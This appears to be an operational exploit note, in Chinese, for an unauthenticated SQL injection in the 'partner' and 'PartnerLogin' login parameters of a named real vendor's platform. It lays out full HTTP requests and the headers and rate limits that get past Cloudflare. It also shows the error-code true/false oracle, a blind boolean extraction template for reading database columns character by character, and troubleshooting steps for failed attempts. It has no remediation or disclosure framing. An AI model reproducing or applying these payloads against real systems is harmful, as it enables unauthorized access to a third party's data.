# VirtualSoft 联盟 / 后台登录口 partner、PartnerLogin 参数 SQL 注入（未鉴权 · 错误码型 + 布尔差分）

## 1. 入口与前提
| 面 | 方法 / 路径 | 注入参数 |
|---|---|---|
| 联盟登录 | `POST /api/api/affiliates/Login` | `partner` |
| 后台登录 | `POST /api/api/apipv/<lang>/Account/Login` | `PartnerLogin` |

- 主机：`admincert.<白标域>`（本次 `admincert.virtualsoft.tech`），ASP.NET 二开 + MySQL 8.0.x。
- 鉴权：无。匿名 POST JSON 即可，不需要账号、Cookie、token。
- Cloudflare 前置：
  - 联盟口必须带 `Referer: https://afiliados.<brand>.com/` 与 `Origin: https://afiliados.<brand>.com/`；
  - 后台口带后台自身源 `Referer/Origin: https://admincert.<白标域>/`；
  - 缺头 → 间歇 403 / `error code: 1009`；HEAD 被拦，只用 POST；单发间隔 ≥3.5s。
- 数据侧：partner / PartnerLogin 被**字符串拼接**进登录查询；username / Password 走参数化或预校验。

## 2. 基线（先跑，记住字节数与错误码）
```http
POST /api/api/affiliates/Login HTTP/2
Host: admincert.<白标域>
Content-Type: application/json
Referer: https://afiliados.<brand>.com/
Origin: https://afiliados.<brand>.com/

{"username":"nx.<rand>@example.invalid","password":"<REDACTED>","partner":8}
```
→ `200` / **199B**
```json
{"HasError":true,"status":false,"success":false,"result":false,"AlertType":"danger",
 "AlertMessage":"Error en la solicitud. Comunicate con soporte, Reporta el codigo de error: 30002",
 "ModelErrors":[]}
```
```http
POST /api/api/apipv/en/Account/Login HTTP/2
Host: admincert.<白标域>
Content-Type: application/json
Referer: https://admincert.<白标域>/
Origin: https://admincert.<白标域>/

{"Username":"nx_<rand>","Password":"<REDACTED>","PartnerLogin":9,"GrecaptchaResponse":""}
```
→ `200` / `130B`，`{"HasError":true,"AlertType":"danger","AlertMessage":"Error en la solicitud. (Report#30002)","ModelErrors":[],"CodeError":"30002"}`
（缺 password 走 115B `Invalid Username and/or password ('.().')`。）

## 3. 判据链（三步，缺一不可）

| # | body 片段 | 现象 | 结论 |
|---|---|---|---|
| ① | `"partner":"8'"` | 199B，错误码 **42000** | MySQL 1064 类语法错误 ⇒ 引号逃逸成功、文本拼接 |
| ② | `"partner":"8' OR VERSION() LIKE '8.0%"` | 199B，错误码 **30001** | 表达式在库内求值且为真 |
| ③ | `"partner":"8' OR VERSION() LIKE '5%"` | 199B，错误码 **30002**（与基线逐字节相同） | 为假 ⇒ 稳定真假分叉，库为 MySQL 8.0.x |

- 三个错误码互不重叠（30002 基线 / 42000 语法 / 30001 真）⇒ 不是全量报错噪声，是数据相关 oracle。
- 同一不存在用户名下只改 partner 即可分叉，`username/password` 保持不变，排除账号状态干扰。

## 4. 后台登录口 PartnerLogin（同一后端、错误文案回吐更狠）
```json
{"Username":"nx_<rand>","Password":"<REDACTED>","PartnerLogin":"8'","GrecaptchaResponse":""}
→ 200 / 130B / {"HasError":true,"AlertType":"danger","AlertMessage":"Error en la solicitud. (Report#42000)","ModelErrors":[],"CodeError":"42000"}

{"Username":"nx_<rand>","Password":"<REDACTED>","PartnerLogin":"8' OR VERSION() LIKE '8.0%","GrecaptchaResponse":""}
→ 200 / 239B / {"HasError":true,"AlertType":"danger",
   "AlertMessage":"El usuario ha sido bloqueado por el sistema debido a que excedió el número de intentos permitidos con clave errónea.   (Report#30001)",
   "ModelErrors":[],"CodeError":30001}

{"...","PartnerLogin":"8' OR VERSION() LIKE '5%",...}
→ 200 / 130B / CodeError 30002（与基线同字节）
```
要点：这个口在真分支会把**完整业务错误文案**一起吐出来（用户被锁定的提示），属于额外的错误信息泄露面。

## 5. 阴性对照（证明注入面只在 partner / PartnerLogin）
- `username` 用 `' OR '1'='1' -- `、`admin'--`、`' or '1'='1`、单引号 `'` → 与基线**逐字节相同**（199B / 30002），且**不**产生 42000 ⇒ 用户名列参数化。
- `PartnerLogin` 用普通值 `9 / -1 / 0`、缺 password → 30002 / 115B，无 42000。
- 没有 `success:true`、没有 token、没有鉴权 Cookie 升级（只有匿名 HttpOnly SessionName）⇒ 注入**不构成认证绕过**，收口为只读 oracle。

## 6. 取数模板
把条件替换成数据相关表达式，TRUE 判 30001、FALSE 判 30002，每次间隔 3.5–5s：
```
partner = 8' OR VERSION() LIKE '8.0%
partner = 8' OR (SELECT ASCII(SUBSTRING(<col>,<n>,1)) FROM <tbl> LIMIT 1)>97
partner = 8' OR LENGTH((SELECT <col> FROM <tbl> LIMIT 1))>10
```
注意：末段字符串不要自己闭合，留给 SQL 模板尾部的单引号补成 `'X'`。

## 7. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 403 / `error code: 1009` | 缺 Referer/Origin 或频率过高 | 补头，间隔拉到 3.5–5s，只用 POST |
| 恒 30002、无 42000 | partner 被 JSON 数字类型转成 int（如 `8` 而非 `"8'"`） | 必须用**字符串**包裹单引号 |
| 30001/30002 不分叉 | 表达式里多了括号/引号导致整句语法错，落 42000 | 重跑 §3 三步自检；确认 payload 无 `--`/`#`/`UNION` |
| 分叉不稳 | 出口 IP 被 CF 限速/挑战 | 降频、重建出口，重跑基线确认 oracle 未漂移 |
| 想拿 UNION/报错回显 | 接口只回 SQLSTATE 数字或固定业务文案，无结果集回显位 | 走布尔位读 |

## 8. 关联
- 同模板同 sink 类、不同入口：`virtualsoft-affiliates-register-partner-quoted-sqli-bool-bli`（注册接口 `/api/api/affiliates/register`，oracle 是 97B「邮箱已存在」/199B 错误封套，SQLSTATE 22007/01000/42000）。
- 本条目专注**登录界面**：错误码为 30001/30002/42000，且多一个后台登录入口 `PartnerLogin`。